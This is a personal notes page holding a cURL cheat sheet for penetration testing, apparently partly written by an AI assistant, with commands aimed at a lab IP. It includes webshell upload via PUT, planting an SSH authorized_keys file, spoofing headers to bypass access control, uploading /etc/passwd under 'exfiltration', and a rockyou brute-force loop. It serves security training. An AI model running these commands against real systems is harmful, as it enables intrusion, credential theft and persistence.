# CURL=============COMMANDS
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ UTILS_HUB]]

```markdown
# 🌐 Advanced cURL Cheat Sheet for Penetration Testing

---

### 🔍 1. Basic Inspection & Header Analysis
Use this to see what the server is "whispering" to the client (Server version, cookies, security headers) without downloading the body.

```bash
curl -I http://10.10.10.15
```
> [!NOTE] **Tactical Breakdown**
> - `-I`: Fetches headers only (uses the `HEAD` method).
> - **Why?** Lets you check for `Server: Apache/2.4.41` or `X-Powered-By: PHP/7.4` instantly. Add `-L` to follow redirects and see the final destination's headers.

---

### 🛠️ 2. Verbose Mode (Full Handshake)
Use this when you need to see the entire communication process, including the SSL/TLS handshake, exact request headers, and server response.

```bash
curl -v http://10.10.10.15
```
> [!TIP] **Analysis Profile**
> - `-v`: Displays everything. Lines starting with `>` are your request; `<` are the server's response; `*` is curl's internal info.
> - **Essential** for debugging why a payload failed or verifying your custom headers are actually being sent.

---

### 🚀 3. Method Testing (Verb Tampering)
Web servers often support more than just `GET` and `POST`. Test for dangerous methods that might allow file manipulation.

```bash
curl -X OPTIONS -v http://10.10.10.15
curl -X PUT -d @shell.php http://10.10.10.15/uploads/shell.php
```
> [!DANGER] **Method Profile**
> - `-X`: Specifies the HTTP method (GET, POST, PUT, DELETE, OPTIONS, TRACE).
> - **Tactical Use:** If `OPTIONS` reveals `PUT` or `DELETE` is allowed, you might be able to upload a webshell directly or delete index files.

---

### 📂 4. POST Requests & Data Submission (APIs & Forms)
The core of interacting with login forms and REST APIs.

```bash
# 1. Simple URL-Encoded Form Data (e.g., Login)
curl -X POST -d "username=admin&password=password123" http://10.10.10.15/login

# 2. JSON Data for REST APIs
curl -X POST -H "Content-Type: application/json" -d '{"user":"admin", "cmd":"ls"}' http://10.10.10.15/api/v2.5/exec

# 3. Read Payload from a File (Great for long JSON or wordlists)
curl -X POST -H "Content-Type: application/json" -d @payload.json http://10.10.10.15/api

# 4. Multipart Form Data (FILE UPLOADS)
curl -X POST -F "file=@/path/to/local/authorized_keys" -F "path=/home/user/.ssh/" http://10.10.10.15/file-upload
```
> [!SUCCESS] **Data Handling**
> - `-d`: Sends data in the request body.
> - `-d @filename`: Reads data directly from a file (prevents shell escaping issues).
> - `-F`: Forces `multipart/form-data` content-type, required for actual file uploads.

---

### 🕵️ 5. User-Agent & Header Spoofing
Bypass basic WAFs, bot-blockers, or access control mechanisms that rely on client metadata.

```bash
# Spoof Mobile User-Agent
curl -A "Mozilla/5.0 (iPhone; CPU iPhone OS 13_2_3 like Mac OS X)" http://10.10.10.15

# Spoof Localhost Access
curl -H "X-Forwarded-For: 127.0.0.1" -H "X-Original-URL: /admin" http://10.10.10.15

# Spoof Referer (e.g., bypassing "must come from login page" checks)
curl -e "http://10.10.10.15/login" http://10.10.10.15/admin
```
> [!ABSTRACT] **Spoofing Logic**
> - `-A`: Sets the **User-Agent**.
> - `-e`: Sets the **Referer** header.
> - `-H`: Adds any custom header. Chain multiple `-H` flags for complex spoofing.

---

### 💾 6. File Handling & Exfiltration
Download tools to a compromised host or interact with file-serving endpoints.

```bash
# Download a file and save with its original remote name
curl -O http://10.10.10.15/tools/linpeas.sh

# Download and save with a specific local name
curl -o local_script.sh http://10.10.10.15/remote_script.sh

# Upload a file via FTP or WebDAV (if supported)
curl -T /etc/passwd ftp://10.10.10.15/uploads/
```

---

### 🍪 7. Cookie Management
Crucial for session hijacking, maintaining state after a login, or testing IDORs.

```bash
# 1. Save cookies received from a login request to a file
curl -c cookies.txt -d "user=admin&pass=123" http://10.10.10.15/login

# 2. Use those saved cookies to access a protected page
curl -b cookies.txt http://10.10.10.15/admin/dashboard

# 3. Pass a raw cookie string directly (no file needed)
curl -b "session_id=abc123xyz; admin=true" http://10.10.10.15/admin
```

---

### 🕸️ 8. Burp Suite Integration & Debugging
Route your curl traffic through Burp Suite to inspect, modify, or send to Param Miner/Intruder.

```bash
# Route through local Burp Proxy (Default port 8080)
curl -x http://127.0.0.1:8080 -k http://10.10.10.15/api

# Route through Burp AND save the exact request to a file to send to a teammate
curl -x http://127.0.0.1:8080 -v --trace-ascii request_dump.txt http://10.10.10.15/api
```
> [!BUG] **Pro Tip**
> Always use `-k` (insecure) when proxying HTTPS through Burp, unless you have explicitly imported Burp's CA certificate into your system's trust store.

---

### ⏱️ 9. Brute-Force & Scripting Helpers
When writing bash loops or using curl alongside tools like Hydra/Medusa.

```bash
# Silent mode (no progress bar) + Output to file (Great for scripting)
curl -s -o response.html http://10.10.10.15/login

# Add a timeout to prevent hanging scripts (e.g., 5 seconds)
curl -m 5 http://10.10.10.15/slow-endpoint

# Rate limiting / Delay between requests (Sleep in bash loop)
for pass in $(cat rockyou.txt); do curl -s -d "p=$pass" http://10.10.10.15/check; sleep 1; done
```

---

### 📂 Quick Reference Table

| Flag | Name | Purpose |
|---|---|---|
| `-I` | Head | Fetch headers only. |
| `-v` | Verbose | Show full request/response handshake. |
| `-s` | Silent | Hide progress meter (ideal for scripts). |
| `-L` | Location | Automatically follow HTTP redirects (301/302). |
| `-k` | Insecure | Ignore SSL/TLS certificate errors (self-signed certs). |
| `-x` | Proxy | Route traffic through a proxy (e.g., `-x http://127.0.0.1:8080`). |
| `-A` | User-Agent | Spoof the User-Agent string. |
| `-e` | Referer | Spoof the Referer header. |
| `-H` | Header | Add a custom HTTP header (can be used multiple times). |
| `-d` | Data | Send URL-encoded data in a POST request body. |
| `-F` | Form | Send multipart/form-data (required for file uploads). |
| `-c` / `-b` | Cookie Jar | **c**: Save cookies to file. **b**: Read cookies from file. |
| `--path-as-is` | Raw Path | Prevents curl from squashing `/../` (Essential for Path Traversal). |
| `-m` | Max Time | Abort the request if it takes longer than X seconds. |

---
*💡 Tip: Copy and paste this directly into Obsidian, Notion, or your preferred markdown viewer. The callout blocks will render beautifully.*
```

### What's New & Why It Helps You:
1. **Multipart Form Data (`-F`)**: Added explicitly because this is exactly what you need for the `/file-upload` REST API endpoint we discussed.
2. **Burp Integration (`-x`)**: Added so you can seamlessly pipe your `curl` commands into Burp Suite to feed Param Miner.
3. **File Reading (`-d @file`)**: Crucial for avoiding shell-escaping nightmares when dealing with large JSON payloads or wordlists.
4. **Scripting Helpers**: Ties directly back to your Brute Forcing PDF knowledge base, showing how to make `curl` behave well in automated loops.

---
> [!INFO] 🗂️ Navigation
> 🏛️ Home → [[🏛️ HOME]]  ·  [[🗂️ UTILS_HUB]]
